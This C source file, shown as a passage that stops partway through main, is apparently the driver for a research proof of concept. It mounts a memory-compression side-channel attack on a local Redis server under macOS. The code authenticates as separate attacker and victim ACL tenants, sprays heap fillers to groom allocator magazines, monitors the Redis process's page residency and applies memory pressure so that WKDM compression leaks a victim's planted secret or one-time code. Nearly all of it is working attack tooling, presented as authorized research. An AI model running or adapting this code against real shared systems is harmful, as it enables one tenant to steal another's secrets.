/* Driver for the redis compression-oracle case study.
 * Flow: spray -> alloc victim+probe -> residency-delta discovery ->
 * pressure -> Stage 1 -> Stage 2 -> verify. Authorized security research. */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <limits.h>
#include <unistd.h>

#include <mach/mach.h>
#include <mach/mach_vm.h>

#include <hiredis/hiredis.h>
#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"
#include "attack_redis_oracle.h"

/* AUTH'd connection; NULL on failure. */
static redisContext *redis_connect_auth(int port, const char *user, const char *pass) {
  redisContext *rc = redisConnect("127.0.0.1", port);
  if (!rc || rc->err) { if (rc) redisFree(rc); return NULL; }
  redisReply *r = redisCommand(rc, "AUTH %s %s", user, pass);
  if (!r || r->type == REDIS_REPLY_ERROR) {
    if (r) { fprintf(stderr, "[auth %s] %s\n", user, r->str ? r->str : "error"); freeReplyObject(r); }
    redisFree(rc);
    return NULL;
  }
  freeReplyObject(r);
  return rc;
}

/* Per-run unique key names; WKDM_RUN_ID shifts key names + spray index base
 * so multiple runs against the same redis don't collide. */
char g_probe_key[32]  = "probe";
char g_victim_key[32] = "victim";
int  g_run_id = 0;
int  g_spray_base = 0;

#define VICTIM_SECRET_OFF    1   /* secret goes at victim_value[1..4] */
#define RUN_ID_STRIDE        200000
#define DEFAULT_PRE_EVICT_TIMEOUT_S 60
#define DEFAULT_CANDIDATE_PRE_EVICT_TIMEOUT_S 30
#define REDIS_MAGAZINE_PAGES 1024
/* A 4 MB xzone magazine holds 256x 16 KB chunks. 192-byte SDS fillers
 * dirty only the first page of each chunk, so a fully-allocated
 * magazine tops out at ~256 resident pages. */
#define REDIS_MAGAZINE_CHUNKS 256
#define PAD_SPRAY_BATCH 500
#define PAD_FINE_BATCH 1
/* Switch to fine-grained spraying once the current magazine is close
 * to saturation. Leaves a small runway (~6 chunks) for fine mode to
 * push across the boundary. */
#define PAD_NEAR_FULL_RESIDENT 250
/* Fine mode must be able to fill the remaining chunks; each new chunk
 * costs up to 73 allocations. Budget 6 chunks * 73 = ~440 singles. */
#define PAD_COMMIT_MAX 500
#define PROBE_MAGAZINE_MAX_RESIDENT 8

typedef struct {
  redisContext *attacker;
  redisContext *victim;
  uint32_t secret_word;
  int post_spray_count;
  int post_spray_start;
} discovery_actions_t;

typedef struct {
  double pre_spray_s;
  double discovery_s;
  double pre_evict_s;
  double stage1_calibration_s;
  double stage1_search_s;
  double stage2_calibration_s;
  double stage2_search_s;
} phase_timings_t;

static double elapsed_since_s(uint64_t start_ns) {
  return (double)(now_ns() - start_ns) / 1e9;
}

static void split_stage_timing(double wall_s, const attack_stats_t *stats,
                               double *cal_s_out, double *search_s_out) {
  double cal_s = 0.0;
  double search_s = 0.0;

  if (stats) {
    cal_s = stats->calibration_s;
    search_s = stats->elapsed_s;
  }
  if (cal_s <= 0.0 && search_s <= 0.0 && wall_s > 0.0) {
    cal_s = wall_s;
  } else {
    double accounted_s = cal_s + search_s;
    if (wall_s > accounted_s) search_s += wall_s - accounted_s;
  }

  if (cal_s_out) *cal_s_out = cal_s;
  if (search_s_out) *search_s_out = search_s;
}

static void log_phase_timing_summary(const phase_timings_t *timings) {
  LOG_INFO("timing_summary pre_spray=%.2fs discovery=%.2fs pre_evict=%.2fs stage1_cal=%.2fs stage1_search=%.2fs stage2_cal=%.2fs stage2_search=%.2fs\n",
           timings->pre_spray_s,
           timings->discovery_s,
           timings->pre_evict_s,
           timings->stage1_calibration_s,
           timings->stage1_search_s,
           timings->stage2_calibration_s,
           timings->stage2_search_s);
}

static int bulk_spray(redisContext *c, int start, int count, int batch) {
  char *zero = calloc(1, FILLER_VALUE_LEN);
  int done = 0;
  while (done < count) {
    int k = (batch < count - done) ? batch : count - done;
    for (int i = 0; i < k; i++) {
      redisAppendCommand(c, "SET k:%09d %b", g_spray_base + start + done + i, zero, (size_t)FILLER_VALUE_LEN);
    }
    for (int i = 0; i < k; i++) {
      redisReply *r = NULL;
      redisGetReply(c, (void**)&r);
      if (r) freeReplyObject(r);
    }
    done += k;
  }
  free(zero);
  return 0;
}

static int highest_magazine_region(const redis_layout_region_t *regs, int nregs,
                                   uint64_t *addr_out, int *resident_out) {
  if (!regs || nregs <= 0) return -1;

  int best = 0;
  for (int i = 1; i < nregs; i++) {
    if (regs[i].addr > regs[best].addr) best = i;
  }
  if (addr_out) *addr_out = regs[best].addr;
  if (resident_out) *resident_out = regs[best].resident;
  return 0;
}

static int highest_partial_magazine_region(const redis_layout_region_t *regs, int nregs,
                                           int full_threshold,
                                           uint64_t *addr_out, int *resident_out) {
  int found = 0;
  uint64_t best_addr = 0;
  int best_resident = 0;

  for (int i = 0; i < nregs; i++) {
    if (regs[i].resident >= full_threshold) continue;
    if (!found || regs[i].addr > best_addr) {
      found = 1;
      best_addr = regs[i].addr;
      best_resident = regs[i].resident;
    }
  }

  if (!found) return -1;
  if (addr_out) *addr_out = best_addr;
  if (resident_out) *resident_out = best_resident;
  return 0;
}

/* Returns the first address present in `regs` that isn't in `baseline`,
 * or 0 if every region in `regs` was already in `baseline`. */
static uint64_t first_new_magazine(const redis_layout_region_t *baseline, int nbaseline,
                                   const redis_layout_region_t *regs, int nregs,
                                   int *resident_out) {
  for (int i = 0; i < nregs; i++) {
    int seen = 0;
    (void)redis_layout_find_region(baseline, nbaseline, regs[i].addr, &seen);
    if (!seen) {
      if (resident_out) *resident_out = regs[i].resident;
      return regs[i].addr;
    }
  }
  return 0;
}

static int pad_to_fresh_magazine(pid_t pid, redisContext *c, int spray_start,
                                 int *extra_sprays_out) {
  redis_layout_region_t regs[REDIS_LAYOUT_MAX_REGS];
  redis_layout_region_t initial[REDIS_LAYOUT_MAX_REGS];
  int ninitial = 0;
  /* Two distinct thresholds:
   *  - fine_switch_threshold: when to slow to one-at-a-time spraying
   *    so we don't overshoot the fresh-magazine boundary.
   *  - partial_threshold: what counts as "still has room". A magazine
   *    with resident < REDIS_MAGAZINE_CHUNKS has untouched chunks and
   *    the next alloc can still land there, so it is NOT fresh.
   */
  int fine_switch_threshold = env_get_int("WKDM_MAGAZINE_FULL_THRESHOLD",
                                          PAD_NEAR_FULL_RESIDENT, 1, REDIS_MAGAZINE_PAGES);
  int partial_threshold = REDIS_MAGAZINE_CHUNKS;
  int max_pad = env_get_int("WKDM_PAD_MAX", 30000, 0, 1000000);
  int fine_commit_max = env_get_int("WKDM_PAD_COMMIT_MAX", PAD_COMMIT_MAX, 0, 1000000);
  int coarse_batch = env_get_int("WKDM_PAD_BATCH", PAD_SPRAY_BATCH, 1, 1000000);
  int sprayed = 0;
  uint64_t highest_addr = 0;
  int highest_resident = 0;
  uint64_t current_addr = 0;
  int current_resident = 0;
  int nregs = redis_layout_snapshot_magazines(pid, regs, REDIS_LAYOUT_MAX_REGS);
  if (nregs <= 0) {
    LOG_WARN("pad-spray: initial magazine snapshot failed\n");
    return -1;
  }
  memcpy(initial, regs, (size_t)nregs * sizeof(regs[0]));
  ninitial = nregs;

  if (highest_magazine_region(regs, nregs, &highest_addr, &highest_resident) < 0) return -1;
  if (highest_partial_magazine_region(regs, nregs, partial_threshold,
                                      &current_addr, &current_resident) < 0) {
    LOG_INFO("pad-spray: no partial magazine found; highest=0x%llx resident=%d\n",
             (unsigned long long)highest_addr, highest_resident);
    if (extra_sprays_out) *extra_sprays_out = 0;
    return 0;
  }

  LOG_INFO("pad-spray: current_magazine=0x%llx resident=%d highest=0x%llx resident=%d fine_switch=%d partial=%d max_pad=%d n_magazines=%d\n",
           (unsigned long long)current_addr, current_resident,
           (unsigned long long)highest_addr, highest_resident,
           fine_switch_threshold, partial_threshold, max_pad, ninitial);

  while (sprayed < max_pad) {
    int step = coarse_batch;
    if (current_resident >= fine_switch_threshold) step = PAD_FINE_BATCH;
    if (current_resident >= REDIS_MAGAZINE_PAGES) step = PAD_FINE_BATCH;
    if (step > max_pad - sprayed) step = max_pad - sprayed;
    if (step <= 0) break;

    if (bulk_spray(c, spray_start + sprayed, step, step < 1000 ? step : 1000) < 0) {
      LOG_WARN("pad-spray: bulk_spray failed after %d extra sprays\n", sprayed);
      return -1;
    }
    sprayed += step;

    nregs = redis_layout_snapshot_magazines(pid, regs, REDIS_LAYOUT_MAX_REGS);
    if (nregs <= 0) {
      LOG_WARN("pad-spray: magazine snapshot failed after %d extra sprays\n", sprayed);
      return -1;
    }

    int new_resident = 0;
    uint64_t new_addr = first_new_magazine(initial, ninitial, regs, nregs, &new_resident);
    int seen_current = 0;
    int latest_current_resident = redis_layout_find_region(regs, nregs, current_addr, &seen_current);

    if (new_addr != 0) {
      LOG_INFO("pad-spray: new_magazine=0x%llx resident=%d after %d extra sprays (n_magazines=%d)\n",
               (unsigned long long)new_addr, new_resident, sprayed, nregs);
      if (extra_sprays_out) *extra_sprays_out = sprayed;
      return 0;
    }

    if (seen_current) current_resident = latest_current_resident;

    if (current_resident >= fine_switch_threshold) {
      LOG_INFO("pad-spray: current_magazine=0x%llx reached resident=%d after %d extra sprays\n",
               (unsigned long long)current_addr, current_resident, sprayed);
      if (fine_commit_max <= 0 || step == PAD_FINE_BATCH || sprayed >= max_pad) break;

      int fine_limit = sprayed + fine_commit_max;
      while (sprayed < max_pad && sprayed < fine_limit) {
        if (bulk_spray(c, spray_start + sprayed, PAD_FINE_BATCH, PAD_FINE_BATCH) < 0) {
          LOG_WARN("pad-spray: fine-grained bulk_spray failed after %d extra sprays\n", sprayed);
          return -1;
        }
        sprayed += PAD_FINE_BATCH;

        nregs = redis_layout_snapshot_magazines(pid, regs, REDIS_LAYOUT_MAX_REGS);
        if (nregs <= 0) {
          LOG_WARN("pad-spray: fine-grained snapshot failed after %d extra sprays\n", sprayed);
          return -1;
        }
        new_addr = first_new_magazine(initial, ninitial, regs, nregs, &new_resident);
        if (new_addr != 0) {
          LOG_INFO("pad-spray: new_magazine=0x%llx resident=%d after %d extra sprays (fine)\n",
                   (unsigned long long)new_addr, new_resident, sprayed);
          if (extra_sprays_out) *extra_sprays_out = sprayed;
          return 0;
        }
      }

      /* Fine mode exhausted its budget without seeing a new magazine.
       * Caller retries the whole discovery attempt with a fresh run_id. */
      LOG_WARN("pad-spray: fine mode exhausted %d singles without boundary (current=0x%llx resident=%d n_magazines=%d)\n",
               fine_commit_max, (unsigned long long)current_addr, current_resident, nregs);
      return -1;
    }
  }

  LOG_WARN("pad-spray: did not reach fresh-magazine boundary after %d extra sprays (current=0x%llx resident=%d n_magazines=%d->%d)\n",
           sprayed, (unsigned long long)current_addr, current_resident, ninitial, nregs);
  return -1;
}

static int filter_discovery_candidates_by_resident(redis_layout_result_t *discovery,
                                                   int max_resident) {
  redis_layout_candidate_t kept[REDIS_LAYOUT_MAX_CANDIDATES];
  int kept_count = 0;

  if (!discovery) return -1;
  memset(kept, 0, sizeof(kept));
  for (int i = 0; i < discovery->candidate_count && i < REDIS_LAYOUT_MAX_CANDIDATES; i++) {
    if (discovery->candidates[i].final_resident > 0 &&
        discovery->candidates[i].final_resident <= max_resident) {
      kept[kept_count++] = discovery->candidates[i];
    }
  }

  if (kept_count <= 0) return -1;

  memset(discovery->candidates, 0, sizeof(discovery->candidates));
  memcpy(discovery->candidates, kept, (size_t)kept_count * sizeof(kept[0]));
  discovery->candidate_count = kept_count;
  discovery->probe_magazine = discovery->candidates[0].addr;
  discovery->final_gain = discovery->candidates[0].final_gain;
  discovery->runnerup_gain = (kept_count > 1) ? discovery->candidates[1].final_gain : 0;
  return 0;
}

/* Zero-filled 192-byte SDS; SETRANGE will populate the filler region. */
static int alloc_probe(redisContext *c) {
  uint8_t zero[FILLER_VALUE_LEN] = {0};
  redisReply *r = redisCommand(c, "SET %s %b", g_probe_key, zero, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

/* Zero-filled 192-byte SDS with secret_word planted at VICTIM_SECRET_OFF. */
static int alloc_victim(redisContext *c, uint32_t secret_word) {
  uint8_t zero[FILLER_VALUE_LEN] = {0};
  redisReply *r = redisCommand(c, "SET %s %b", g_victim_key, zero, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  r = redisCommand(c, "SETRANGE %s %d %b", g_victim_key, VICTIM_SECRET_OFF, &secret_word, (size_t)4);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int discovery_drain_step(void *opaque, int index) {
  discovery_actions_t *a = (discovery_actions_t *)opaque;
  uint8_t zero_buf[FILLER_VALUE_LEN] = {0};
  char dkey[48];
  snprintf(dkey, sizeof dkey, "victim:drain:%06d:%09d", g_run_id, index);
  redisReply *r = redisCommand(a->victim, "SET %s %b", dkey, zero_buf, (size_t)FILLER_VALUE_LEN);
  if (!r) return -1;
  freeReplyObject(r);
  return 0;
}

static int discovery_alloc_victim_step(void *opaque, int index) {
  discovery_actions_t *a = (discovery_actions_t *)opaque;
  (void)index;
  return alloc_victim(a->victim, a->secret_word);
}

static int discovery_alloc_probe_step(void *opaque, int index) {
  discovery_actions_t *a = (discovery_actions_t *)opaque;
  (void)index;
  return alloc_probe(a->attacker);
}

static int discovery_post_spray_step(void *opaque, int index) {
  discovery_actions_t *a = (discovery_actions_t *)opaque;
  (void)index;
  int rc = bulk_spray(a->attacker, a->post_spray_start, a->post_spray_count, 1000);
  if (rc < 0) return rc;
  int settle_ms = env_get_int("WKDM_POST_SPRAY_SETTLE_MS", 0, 0, 60000);
  if (settle_ms > 0) usleep((useconds_t)settle_ms * 1000);
  return 0;
}

static int normalize_run_id(int run_id) {
  int max_run_id = INT_MAX / RUN_ID_STRIDE;
  if (max_run_id <= 0) return 0;
  if (run_id < 0) run_id = -run_id;
  return run_id % (max_run_id + 1);
}

static int make_auto_run_id(int salt) {
  uint64_t mix = now_ns() ^ ((uint64_t)getpid() << 17) ^ ((uint64_t)(salt + 1) * 0x9e3779b97f4a7c15ULL);
  return normalize_run_id((int)(mix & 0x7fffffff));
}

static void set_run_namespace(int run_id) {
  g_run_id = normalize_run_id(run_id);
  g_spray_base = g_run_id * RUN_ID_STRIDE;
  snprintf(g_probe_key, sizeof g_probe_key, "probe:%06d", g_run_id);
  snprintf(g_victim_key, sizeof g_victim_key, "victim:%06d", g_run_id);
}

static void log_discovery_candidates(const redis_layout_result_t *discovery) {
  for (int i = 0; i < discovery->candidate_count; i++) {
    LOG_INFO("candidate[%d]=0x%llx final_gain=%d post_gain=%d step_gain=%d final_resident=%d new=%d dist=0x%llx\n",
             i,
             (unsigned long long)discovery->candidates[i].addr,
             discovery->candidates[i].final_gain,
             discovery->candidates[i].post_gain,
             discovery->candidates[i].step_gain,
             discovery->candidates[i].final_resident,
             discovery->candidates[i].is_new_region,
             (unsigned long long)discovery->candidates[i].trigger_distance);
  }
}

static int warm_and_wait_magazine(redisContext *c, pid_t pid, attack_ctx_t *ctx,
                                  int timeout_s, int pre_evict_target,
                                  int pre_evict_desired, int pre_evict_stable_polls) {
  uint32_t keepwarm[ATTACK_SEND_LEN] = {0};
  uint64_t evict_deadline = now_ns() + (uint64_t)timeout_s * 1000000000ULL;
  int cur = -1;
  int best = INT_MAX;
  int best_streak = 0;

  while (now_ns() < evict_deadline) {
    redis_send_prefix_key(c, g_probe_key, keepwarm, ATTACK_SEND_LEN);
    cur = region_resident_pages(pid, ctx->magazine_addr);
    if (cur >= 0 && cur <= pre_evict_target) {
      if (cur < best) {
        best = cur;
        best_streak = 1;
      } else if (cur == best) {
        best_streak++;
      }
      if (best <= pre_evict_desired && best_streak >= pre_evict_stable_polls) break;
    }
    LOG_INFO("  magazine 0x%llx resident = %d (best=%d waiting for <= %d desired=%d)...\n",
             (unsigned long long)ctx->magazine_addr,
             cur, best == INT_MAX ? -1 : best, pre_evict_target, pre_evict_desired);
    usleep(2000000);
  }

  if (best == INT_MAX) return -1;
  ctx->magazine_baseline_resident = (best > 0) ? best : 1;
  {
    int drop_min_env = env_get_int("WKDM_PROBE_DROP_MIN", 0, 0, 256);
    ctx->magazine_drop_min = (drop_min_env > 0) ? drop_min_env : 1;
  }
  return 0;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  if (argc < 4) {
    fprintf(stderr, "usage: %s <redis_port> <redis_pid> <secret_hex> "
                    "[scan_lo_upper22 scan_hi_upper22]\n", argv[0]);
    return 1;
  }
  int port = atoi(argv[1]);
  pid_t pid = atoi(argv[2]);
  uint32_t secret = (uint32_t)strtoul(argv[3], NULL, 0);
  uint32_t scan_lo = 0, scan_hi = (1u << 22) - 1;
  if (argc >= 6) {
    scan_lo = (uint32_t)strtoul(argv[4], NULL, 0);
    scan_hi = (uint32_t)strtoul(argv[5], NULL, 0);
  }

  /* Numeric-OTP mode: secret is a 4-character ASCII decimal string.
   * If WKDM_NUMERIC_OTP=1 and the planted secret arg is "random", we
   * generate a random 4-digit OTP and pack it as the 32-bit secret_word
   * in little-endian order so byte[0] is the leftmost printable digit. */
  int numeric_otp = env_get_int("WKDM_NUMERIC_OTP", 0, 0, 1);
  if (numeric_otp && argv[3]) {
    int len = (int)strlen(argv[3]);
    if (strcmp(argv[3], "random") == 0) {
      srandom((unsigned)now_ns());
      uint8_t bytes[4];
      for (int i = 0; i < 4; i++) bytes[i] = (uint8_t)('0' + (random() % 10));
      memcpy(&secret, bytes, 4);
      fprintf(stderr, "[WKDM-OTP] generated random 4-digit OTP = \"%c%c%c%c\" (secret_word=0x%08x)\n",
              bytes[0], bytes[1], bytes[2], bytes[3], secret);
    } else if (len == 4) {
      /* Treat 4-char arg as ASCII OTP string. */
      memcpy(&secret, argv[3], 4);
      fprintf(stderr, "[WKDM-OTP] 4-digit OTP = \"%.4s\" (secret_word=0x%08x)\n",
              argv[3], secret);
    }
  }

  /* WKDM_RUN_ID gives each run a disjoint key namespace and spray index
   * base; ':' separator matches ACL patterns ~probe:* / ~victim:* / ~k:*.
   * When unset, pick a fresh namespace per invocation. */
  const char *run_id_env = getenv("WKDM_RUN_ID");
  int auto_run_id = !(run_id_env && run_id_env[0]);
  int base_run_id = auto_run_id ? make_auto_run_id(0) : normalize_run_id(atoi(run_id_env));
  set_run_namespace(base_run_id);

  LOG_PHASE("Attacker start (redis case study)\n");
  LOG_INFO("port=%d pid=%d secret=0x%08x scan=[0x%06x..0x%06x] run_id=%d probe_key=%s victim_key=%s spray_base=%d run_id_mode=%s\n",
           port, pid, secret, scan_lo, scan_hi, g_run_id, g_probe_key, g_victim_key, g_spray_base,
           auto_run_id ? "auto" : "explicit");

  /* Two-tenant ACL mode is the only supported mode; setup_acl.sh provisions
   * users and admin-only CONFIG SETs out-of-band. */
  const char *atk_user = getenv("WKDM_ATTACKER_USER");
  const char *atk_pass = getenv("WKDM_ATTACKER_PASS");
  const char *vic_user = getenv("WKDM_VICTIM_USER");
  const char *vic_pass = getenv("WKDM_VICTIM_PASS");

  redisContext *c     = redis_connect_auth(port, atk_user, atk_pass);
  redisContext *c_vic = redis_connect_auth(port, vic_user, vic_pass);
  LOG_INFO("attacker=%s victim=%s\n", atk_user, vic_user);

  int discovery_attempts = auto_run_id ? env_get_int("WKDM_DISCOVERY_ATTEMPTS", 8, 1, 64) : 1;
  int layout_attempts = env_get_int("WKDM_LAYOUT_ATTEMPTS", 3, 1, 16);
  phase_timings_t timings = {0};

  for (int layout_attempt = 0; layout_attempt < layout_attempts; layout_attempt++) {
    uint64_t probe_magazine = 0;
    int post_spray_n = POST_SPRAY_COUNT;
    int post_spray_start = PRE_SPRAY_COUNT;
    redis_layout_result_t discovery = {0};

    LOG_PHASE("Layout attempt %d/%d...\n", layout_attempt + 1, layout_attempts);

    {
      int discovered = 0;
    for (int attempt = 0; attempt < discovery_attempts; attempt++) {
      if (auto_run_id) set_run_namespace(make_auto_run_id(attempt));
      LOG_PHASE("Discovery attempt %d/%d on run_id=%d...\n",
                attempt + 1, discovery_attempts, g_run_id);
      LOG_INFO("namespace probe_key=%s victim_key=%s spray_base=%d\n",
               g_probe_key, g_victim_key, g_spray_base);

      if (PRE_SPRAY_COUNT > 0) {
        LOG_PHASE("Pre-spray: %d fillers...\n", PRE_SPRAY_COUNT);
        uint64_t ts = now_ns();
        bulk_spray(c, 0, PRE_SPRAY_COUNT, 1000);
        {
          double pre_spray_s = elapsed_since_s(ts);
          timings.pre_spray_s += pre_spray_s;
          LOG_INFO("pre-spray done in %.2fs (total %.2fs)\n",
                   pre_spray_s, timings.pre_spray_s);
        }
      }

      {
        int pad_extra = 0;
        uint64_t ts = now_ns();
        if (pad_to_fresh_magazine(pid, c, PRE_SPRAY_COUNT, &pad_extra) < 0) {
          LOG_WARN("pad-spray failed before discovery attempt %d\n", attempt + 1);
          continue;
        }
        post_spray_start = PRE_SPRAY_COUNT + pad_extra;
        if (pad_extra > 0) {
          double pad_s = elapsed_since_s(ts);
          timings.pre_spray_s += pad_s;
          LOG_INFO("pad-spray added %d fillers in %.2fs; post_spray_start=%d total_pre_spray=%.2fs\n",
                   pad_extra, pad_s, post_spray_start, timings.pre_spray_s);
        } else {
          LOG_INFO("pad-spray added 0 fillers; post_spray_start=%d\n",
                   post_spray_start);
        }
      }

      discovery_actions_t actions = {
        .attacker = c,
        .victim = c_vic,
        .secret_word = secret,
        .post_spray_count = post_spray_n,
        .post_spray_start = post_spray_start,
      };

      memset(&discovery, 0, sizeof(discovery));
      LOG_PHASE("Discovery: drain, alloc victim+probe, seal, then score magazines...\n");
      uint64_t discovery_start = now_ns();
      int discovery_rc = find_probe_magazine(pid,
                                             discovery_drain_step,
                                             discovery_alloc_victim_step,
                                             discovery_alloc_probe_step,
                                             discovery_post_spray_step,
                                             &actions,
                                             &discovery);
      {
        double discovery_s = elapsed_since_s(discovery_start);
        timings.discovery_s += discovery_s;
        LOG_INFO("discovery done in %.2fs (total %.2fs)\n",
                 discovery_s, timings.discovery_s);
      }
      if (discovery_rc == 0) {
        int fresh_resident_max =
          env_get_int("WKDM_PROBE_MAG_MAX_RESIDENT", PROBE_MAGAZINE_MAX_RESIDENT, 1, REDIS_MAGAZINE_PAGES);
        if (filter_discovery_candidates_by_resident(&discovery, fresh_resident_max) < 0) {
          LOG_WARN("discovery attempt %d rejected: no probe magazine with resident <= %d after post-spray\n",
                   attempt + 1, fresh_resident_max);
          /* Diagnostic: dump what discovery actually returned, plus the
           * global bin-192 residency distribution, so we can tell whether
           * the rejection is "all candidates too hot" or "no fresh chunk
           * activated at all". */
          LOG_INFO("rejected candidate_count=%d\n", discovery.candidate_count);
          int dump_n = discovery.candidate_count;
          if (dump_n > 16) dump_n = 16;
          for (int i = 0; i < dump_n; i++) {
            LOG_INFO("  rej_candidate[%d]=0x%llx final_resident=%d final_gain=%d new=%d\n",
                     i,
                     (unsigned long long)discovery.candidates[i].addr,
                     discovery.candidates[i].final_resident,
                     discovery.candidates[i].final_gain,
                     discovery.candidates[i].is_new_region);
          }
          redis_layout_region_t all_regs[REDIS_LAYOUT_MAX_REGS];
          int all_n = redis_layout_snapshot_magazines(pid, all_regs, REDIS_LAYOUT_MAX_REGS);
          if (all_n > 0) {
            int b0 = 0, b1 = 0, b2 = 0, b3 = 0, b4 = 0;
            int total = 0, min_r = INT_MAX, max_r = 0;
            for (int i = 0; i < all_n; i++) {
              int r = all_regs[i].resident;
              total += r;
              if (r < min_r) min_r = r;
              if (r > max_r) max_r = r;
              if (r <= 8) b0++;
              else if (r <= 32) b1++;
              else if (r <= 128) b2++;
              else if (r <= 512) b3++;
              else b4++;
            }
            LOG_INFO("global_mags n=%d total_resident=%d min=%d max=%d "
                     "buckets <=8:%d <=32:%d <=128:%d <=512:%d >512:%d\n",
                     all_n, total, min_r, max_r, b0, b1, b2, b3, b4);
            int shown = 0;
            for (int i = 0; i < all_n && shown < 8; i++) {
              if (all_regs[i].resident <= 32) {
                LOG_INFO("  low_mag[%d]=0x%llx resident=%d\n",
                         i, (unsigned long long)all_regs[i].addr, all_regs[i].resident);
                shown++;
              }
            }
          } else {
            LOG_INFO("global_mags snapshot failed (n=%d)\n", all_n);
          }
          continue;
        }
        LOG_INFO("probe_magazine post-spray resident=%d pages (threshold=%d)\n",
                 discovery.candidates[0].final_resident, fresh_resident_max);
        discovered = 1;
        break;
      }
      LOG_WARN("discovery attempt %d failed after %d drain SETs\n",
               attempt + 1,
               env_get_int("WKDM_DISCOVERY_MAX_DRAINS", 1000, 1, INT_MAX));
    }

    if (!discovered) {
      LOG_ERROR("discovery failed after %d attempts\n", discovery_attempts);
      if (layout_attempt + 1 < layout_attempts) {
        LOG_WARN("retrying full layout attempt with a fresh namespace\n");
        continue;
      }
      redisFree(c);
      redisFree(c_vic);
      return 2;
    }

    probe_magazine = discovery.probe_magazine;
    LOG_INFO("trigger_magazine=0x%llx trigger_delta=%d drains=%d trigger_candidates=%d new_regions=%d\n",
             (unsigned long long)discovery.trigger_magazine,
             discovery.trigger_delta,
             discovery.drains_issued,
             discovery.trigger_candidates,
             discovery.trigger_new_regions);
    LOG_INFO("probe_magazine=0x%llx final_gain=%d runnerup=%d fallback=%d candidate_count=%d\n",
             (unsigned long long)discovery.probe_magazine,
             discovery.final_gain,
             discovery.runnerup_gain,
             discovery.fallback_used,
             discovery.candidate_count);
    log_discovery_candidates(&discovery);
  }

  /* Post-spray: seal remaining slots in the victim+probe chunk so no
   * other compression events come from this chunk during the attack.
   *
   * Slots used before post-spray:
   * Drain path: 1 (last drain SET) + victim + probe = 3 slots used
   * before post-spray, so POST_SPRAY_COUNT = SLOTS_PER_CHUNK-3 fully
   * seals the chunk during discovery. */
  LOG_INFO("victim+probe chunk fully sealed during discovery\n");

  /* Fill the remaining 255 chunks of the fresh probe magazine with
   * attacker fillers so victim-side or redis-background SDS allocations
   * cannot land in the same magazine and inflate its residency during
   * the attack. The chunk containing victim+probe is already sealed
   * above; here we occupy every other chunk in the same 4 MB magazine. */
  int fill_mag_after_seal = env_get_int("WKDM_FILL_MAGAZINE_AFTER_SEAL", 1, 0, 1);
  if (fill_mag_after_seal) {
    int chunks_remaining = 255;
    int mag_fill_count = chunks_remaining * SLOTS_PER_CHUNK;
    int mag_fill_start = post_spray_start + post_spray_n;
    uint64_t fill_start_ns = now_ns();
    LOG_PHASE("Magazine fill: %d fillers to occupy remaining chunks of fresh magazine...\n",
              mag_fill_count);
    bulk_spray(c, mag_fill_start, mag_fill_count, 1000);
    LOG_INFO("magazine fill done in %.2fs (%d fillers)\n",
             elapsed_since_s(fill_start_ns), mag_fill_count);
  }

  if (redis_enter_lowpage_mode(c) < 0) {
    LOG_WARN("redis_enter_lowpage_mode failed on attacker connection; continuing in SKIP-per-call mode\n");
  } else {
    LOG_INFO("attacker connection in low-page-dirty mode (NO-TOUCH ON, REPLY OFF)\n");
  }

  uint64_t magazine_addr = probe_magazine;
  int candidate_count = discovery.candidate_count > 0 ? discovery.candidate_count : 1;
  redis_layout_candidate_t candidate_list[REDIS_LAYOUT_MAX_CANDIDATES];
  memset(candidate_list, 0, sizeof(candidate_list));
  if (discovery.candidate_count > 0) {
    memcpy(candidate_list, discovery.candidates,
           (size_t)discovery.candidate_count * sizeof(candidate_list[0]));
  } else {
    candidate_list[0].addr = probe_magazine;
  }

  attack_ctx_t ctx = {
    .rc = c,
    .victim_pid = pid,
    .probe_key = g_probe_key,
    .magazine_addr = magazine_addr,
    .magazine_baseline_resident = 0,
    .magazine_drop_min = 1,
    .numeric_otp = numeric_otp,
  };

  pressure_t pressure = {0};
  pin_perf_core(ATTACK_ATTACKER_CORE_TAG);
  uint64_t phys = get_phys_mem();
  int pressure_margin = env_get_int("WKDM_PRESSURE_MARGIN_MB", ATTACK_PRESSURE_MARGIN_MB, 1, 100000);
  int churn_workers   = env_get_int("WKDM_CHURN_WORKERS",     ATTACK_CHURN_WORKERS, 1, 32);
  int churn_window    = env_get_int("WKDM_CHURN_WINDOW_PCT",  ATTACK_CHURN_WINDOW_PCT, 1, 100);
  LOG_PHASE("Setting up memory pressure (margin=%dMB workers=%d window=%d%%)...\n",
            pressure_margin, churn_workers, churn_window);
  if (setup_pressure(&pressure, phys,
                     pressure_margin,
                     churn_window,
                     churn_workers, ATTACK_CHURN_CORE_TAG_BASE, 0) < 0) {
    LOG_ERROR("pressure setup failed\n");
    redisFree(c);
    redisFree(c_vic);
    return 1;
  }

  int pre_evict_target = env_get_int("WKDM_PRE_EVICT_TARGET", 1, 1, 256);
  int pre_evict_desired = env_get_int("WKDM_PRE_EVICT_DESIRED", 1, 1, 256);
  int pre_evict_stable_polls = env_get_int("WKDM_PRE_EVICT_STABLE_POLLS", 2, 1, 64);
  int retries = env_get_int("WKDM_ATTACK_RETRIES", ATTACK_DEFAULT_RETRIES, 1, 10000);
  int margin  = env_get_int("WKDM_ATTACK_MARGIN",  ATTACK_CLASSIFY_MARGIN, 0, 10000);
  int stage1_retries_default = numeric_otp ? 16 : retries;
  int stage1_retries = env_get_int("WKDM_STAGE1_RETRIES", stage1_retries_default, 1, 10000);
  int stage2_retries = env_get_int("WKDM_STAGE2_RETRIES", retries, 1, 10000);
  int stage1_margin = env_get_int("WKDM_STAGE1_MARGIN", margin, 0, 10000);
  int stage2_margin = env_get_int("WKDM_STAGE2_MARGIN", margin, 0, 10000);
  int stage1_attempts_default = numeric_otp ? 2 : 3;
  int stage2_attempts_default = numeric_otp ? 1 : 2;
  int stage1_attempts = env_get_int("WKDM_STAGE1_ATTEMPTS", stage1_attempts_default, 1, 16);
  int stage2_attempts = env_get_int("WKDM_STAGE2_ATTEMPTS", stage2_attempts_default, 1, 16);

  {
    int candidate_pre_evict_timeout_s =
      env_get_int("WKDM_CANDIDATE_PRE_EVICT_TIMEOUT_S", DEFAULT_CANDIDATE_PRE_EVICT_TIMEOUT_S, 1, 3600);
